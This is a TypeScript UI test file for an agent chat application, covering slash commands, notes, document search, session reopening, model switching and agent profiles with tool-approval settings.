test("slash commands are completed first and sent with a second Enter", async () => {
  const report = await chat();
  const message = screen.getByRole<HTMLTextAreaElement>("textbox", { name: "Message" });
  await user.type(message, "/");
  expect(screen.queryByRole("listbox")).toBeNull();
  report({
    type: "update",
    update: {
      sessionUpdate: "available_commands_update",
      availableCommands: [
        { name: "add", description: "Add files", input: { hint: "<files>" } },
        { name: "ask", description: "Only answer" },
        { name: "ls", description: "List files" },
      ],
    },
  });
  expect(within(screen.getByRole("listbox")).getAllByRole("option")).toHaveLength(3);
  await user.type(message, "a{ArrowDown}");
  expect(within(screen.getByRole("listbox")).getByRole("option", { selected: true }).textContent).toContain("/ask");
  await user.type(message, "{Enter}");
  expect(message.value).toBe("/ask");
  expect(api.sendPrompt).not.toHaveBeenCalled();
  await user.type(message, "{Enter}");
  expect(api.sendPrompt).toHaveBeenCalledWith(ANY, "/ask");
  report({ type: "update", update: { sessionUpdate: "current_mode_update", currentModeId: "ask" } }, ended);
  expect(screen.getByRole<HTMLSelectElement>("combobox", { name: "Mode" }).value).toBe("ask");

  await user.type(message, "/");
  await user.click(screen.getByRole("option", { name: /add/ }));
  expect(message.value).toBe("/add ");
  expect(screen.queryByRole("listbox")).toBeNull();
  // A message that only looks like a command is sent as it is.
  await user.clear(message);
  await user.type(message, "/x{Enter}");
  expect(api.sendPrompt).toHaveBeenLastCalledWith(ANY, "/x");
});

const note = (name: string, scope: api.Scope = "project"): api.Note => ({
  scope,
  name,
  description: `About ${name}`,
  path: `/notes/${name}.md`,
});

test("notes are written, edited and deleted after a question", async () => {
  vi.mocked(api.listNotes).mockResolvedValue([]);
  await chat();
  await go("Knowledge");
  expect(await screen.findByText("No notes yet.")).toBeTruthy();
  await go("New note");
  await user.type(screen.getByRole("textbox", { name: "Description" }), "Use tabs");
  await user.type(screen.getByRole("textbox", { name: "Text" }), "Always.");
  // Looking at the chat keeps the draft; a refused note keeps it, too.
  await go("Chat");
  await go("Knowledge");
  vi.mocked(api.writeNote).mockRejectedValueOnce("there is already a note");
  await go("Save note");
  expect(await screen.findByText("there is already a note")).toBeTruthy();
  vi.mocked(api.listNotes).mockResolvedValue([note("tabs")]);
  await go("All projects");
  await go("Save note");
  const text = { description: "Use tabs", text: "Always." };
  expect(api.writeNote).toHaveBeenLastCalledWith(ANY, "user", null, text);

  vi.mocked(api.readNote).mockResolvedValue({ description: "About tabs", text: "Old" });
  await user.click(await screen.findByText("About tabs"));
  await screen.findByText("Old");
  await go("Edit tabs");
  await user.type(screen.getByRole("textbox", { name: "Text" }), " and new");
  await go("Save note");
  const edited = { description: "About tabs", text: "Old and new" };
  expect(api.writeNote).toHaveBeenLastCalledWith(ANY, "project", "tabs", edited);

  vi.mocked(api.confirmDelete).mockResolvedValueOnce(false);
  const remove = () => user.click(screen.getByRole("button", { name: "Delete tabs", hidden: true }));
  await remove();
  expect(api.deleteNote).not.toHaveBeenCalled();
  vi.mocked(api.confirmDelete).mockResolvedValueOnce(true);
  await remove();
  expect(api.deleteNote).toHaveBeenCalledWith(ANY, note("tabs"));
});

test("documents are added to the chosen scope and searched", async () => {
  const manual = { scope: "user" as const, name: "a/manual.md", path: "/d/a/manual.md", bytes: 2000 };
  vi.mocked(api.listNotes).mockResolvedValue(null);
  vi.mocked(api.listDocuments).mockResolvedValue({ documents: [manual], formats: "md" });
  await chat();
  await go("Knowledge");
  expect(await screen.findByText(/Memory is switched off/)).toBeTruthy();
  await go("Documents");
  expect(await screen.findByText("No documents yet.")).toBeTruthy();
  await go("All projects");
  expect(screen.getByText("a/manual.md")).toBeTruthy();
  vi.mocked(api.chooseDocuments).mockResolvedValue(["/x/spec.md"]);
  await go("Add files…");
  expect(api.addDocuments).toHaveBeenCalledWith(ANY, "user", ["/x/spec.md"], undefined);

  const excerpt = { location: "docs/a/manual.md:3", title: "Setup", text: "Turn it on." };
  vi.mocked(api.searchDocuments).mockResolvedValue({
    excerpts: [excerpt],
    semantic: true,
    warning: null,
  });
  await user.type(screen.getByRole("searchbox", { name: "Search documents" }), "start{Enter}");
  expect(await screen.findByText("Turn it on.")).toBeTruthy();
  expect(screen.getByText(/Ranked by meaning/)).toBeTruthy();
});

test("an earlier chat is opened, continued after a restart and deleted", async () => {
  const chats: api.SessionInfo[] = [
    { sessionId: "old-1", title: "Rename things", updatedAt: "2026-12-01T10:00:00Z" },
    { sessionId: "old-2", title: null },
  ];
  vi.mocked(api.listSessions).mockResolvedValue(chats);
  await chat();
  expect(api.startAgent).toHaveBeenLastCalledWith(ANY, "/project", null, expect.anything(), null);
  // The conversation arrives while the session is opened.
  vi.mocked(api.startAgent).mockImplementation((_task, _project, session, onEvent) => {
    onEvent({
      type: "update",
      update: { sessionUpdate: "user_message_chunk", content: { type: "text", text: "Old question" } },
    });
    onEvent(say("Old answer"));
    return Promise.resolve({ ...info, sessionId: session! });
  });
  await openTab(/^Chats 2/);
  await user.click(await screen.findByRole("button", { name: /^Rename things/ }));
  const log = () => within(screen.getByRole("log"));
  expect(await log().findByText("Old question")).toBeTruthy();
  expect(screen.getByText("Old answer")).toBeTruthy();
  // The open chat is not among the earlier ones.
  expect(screen.queryByRole("button", { name: /^Rename things/ })).toBeNull();

  await go("Stop agent");
  await go("Start agent");
  await screen.findByText("running");
  expect(api.startAgent).toHaveBeenLastCalledWith(ANY, "/project", "old-1", expect.anything(), null);
  expect(log().getAllByText("Old question")).toHaveLength(1);

  vi.mocked(api.confirmDelete).mockResolvedValue(true);
  vi.mocked(api.listSessions).mockResolvedValue(chats.slice(0, 1));
  await go("Delete chat Untitled chat");
  expect(api.deleteSession).toHaveBeenCalledWith(ANY, "old-2");
  await waitFor(() => expect(screen.queryByText("Untitled chat")).toBeNull());

  vi.mocked(api.startAgent).mockResolvedValue(info);
  await go("New chat");
  await screen.findByText("running");
  expect(api.startAgent).toHaveBeenLastCalledWith(ANY, "/project", null, expect.anything(), null);
  expect(screen.queryByText("Old question")).toBeNull();
});

test("a chat that cannot be opened does not block the next start", async () => {
  vi.mocked(api.listSessions).mockResolvedValue([{ sessionId: "old-1", title: "Gone" }]);
  await chat();
  vi.mocked(api.startAgent).mockRejectedValueOnce({ message: "there is no session", log: [] });
  await openTab(/^Chats 1/);
  await user.click(await screen.findByRole("button", { name: /^Gone/ }));
  expect(await screen.findByText("there is no session")).toBeTruthy();
  await go("Start agent");
  await screen.findByText("running");
  expect(api.startAgent).toHaveBeenLastCalledWith(ANY, "/project", null, expect.anything(), null);
});

test("the model is changed for the open chat, also by a command", async () => {
  vi.mocked(api.loadLibrary).mockResolvedValue({ path: "", sources: [], error: null });
  const report = await chat({ favoriteModels: ["work/b"] });
  const picker = screen.getByRole<HTMLInputElement>("combobox", { name: "Model" });
  expect(picker.value).toBe("openai/gpt-a");
  vi.mocked(api.setModel).mockResolvedValue("work/b");
  await user.click(picker);
  await user.click(await screen.findByRole("option", { name: /work\/b/ }));
  expect(api.setModel).toHaveBeenCalledWith(ANY, "work/b");
  await waitFor(() => expect(picker.value).toBe("work/b"));
  const configOptions = [{ id: "model", currentValue: "work/c" }];
  report({ type: "update", update: { sessionUpdate: "config_option_update", configOptions } });
  expect(picker.value).toBe("work/c");
});

test("the agent profile is chosen for the open chat and brings its mode and model", async () => {
  const profile = (currentValue: string): api.ConfigOption => ({
    id: "profile",
    currentValue,
    options: [
      { value: "none", name: "No profile" },
      { value: "reviewer", name: "reviewer", description: "Reviews changes" },
    ],
  });
  await chat();
  expect(screen.queryByRole("combobox", { name: "Profile" })).toBeNull();
  vi.mocked(api.startAgent).mockResolvedValue({ ...info, options: [profile("none")] });
  await go("Stop agent");
  await go("Start agent");
  const select = await screen.findByRole<HTMLSelectElement>("combobox", { name: "Profile" });
  expect(select.value).toBe("none");
  vi.mocked(api.setProfile).mockResolvedValue([
    { id: "mode", currentValue: "ask" },
    { id: "model", currentValue: "work/b" },
    profile("reviewer"),
  ]);
  await user.selectOptions(select, "reviewer");
  expect(api.setProfile).toHaveBeenCalledWith(ANY, "reviewer");
  await waitFor(() => expect(select.value).toBe("reviewer"));
  expect(screen.getByRole<HTMLSelectElement>("combobox", { name: "Mode" }).value).toBe("ask");
  expect(screen.getByRole<HTMLInputElement>("combobox", { name: "Model" }).value).toBe("work/b");
});

test("a profile gets rules and a model, and the chat can start with it", async () => {
  const source = { id: "work", name: "Work" } as api.ModelSource;
  vi.mocked(api.loadLibrary).mockResolvedValue({ path: "", sources: [source], error: null });
  vi.mocked(api.libraryModels).mockResolvedValue({
    models: [{ id: "work/b" } as api.LibraryModel],
    problem: null,
  });
  await open([layer("user", {}), layer("project", {})]);
  await go("Agent profiles");
  await user.type(field("profiles").getByLabelText("New name"), "reviewer{Enter}");
  // A list instead of free text, once the servers have answered.
  await user.click(field("profiles.reviewer.model").getByRole("textbox"));
  await user.click(await field("profiles.reviewer.model").findByRole("combobox"));
  await user.click(await screen.findByRole("option", { name: /work\/b/ }));
  await user.click(field("profiles.reviewer.approvals").getByText("approvals"));
  const rule = field("profiles.reviewer.approvals.tools").getByLabelText<HTMLSelectElement>("edit_file");
  expect(rule.options[0]!.text).toBe("As without the profile");
  await user.selectOptions(rule, "never");
  // A rule for all tools shows at each one.
  const tools = field("profiles.reviewer.approvals.tools");
  await user.type(tools.getByLabelText("Other tool, e.g. server/*"), "*{Enter}");
  expect(tools.getByLabelText<HTMLSelectElement>("read_file").options[0]!.text).toBe("Not set (ask)");
  await user.click(tools.getByRole("button", { name: "Remove *" }));
  const start = field("agent-profile").getByRole<HTMLSelectElement>("combobox");
  expect([...start.options].map(({ text }) => text)).toEqual(["Not set (none)", "none", "reviewer"]);
  await user.selectOptions(start, "reviewer");
  await go("Save");
  expect(api.saveConfig).toHaveBeenCalledWith("/project", "user", [
    {
      kind: "set",
      path: ["profiles"],
      value: { reviewer: { model: "work/b", approvals: { tools: { edit_file: "never" } } } },
    },
    { kind: "set", path: ["agent-profile"], value: "reviewer" },
  ]);
});
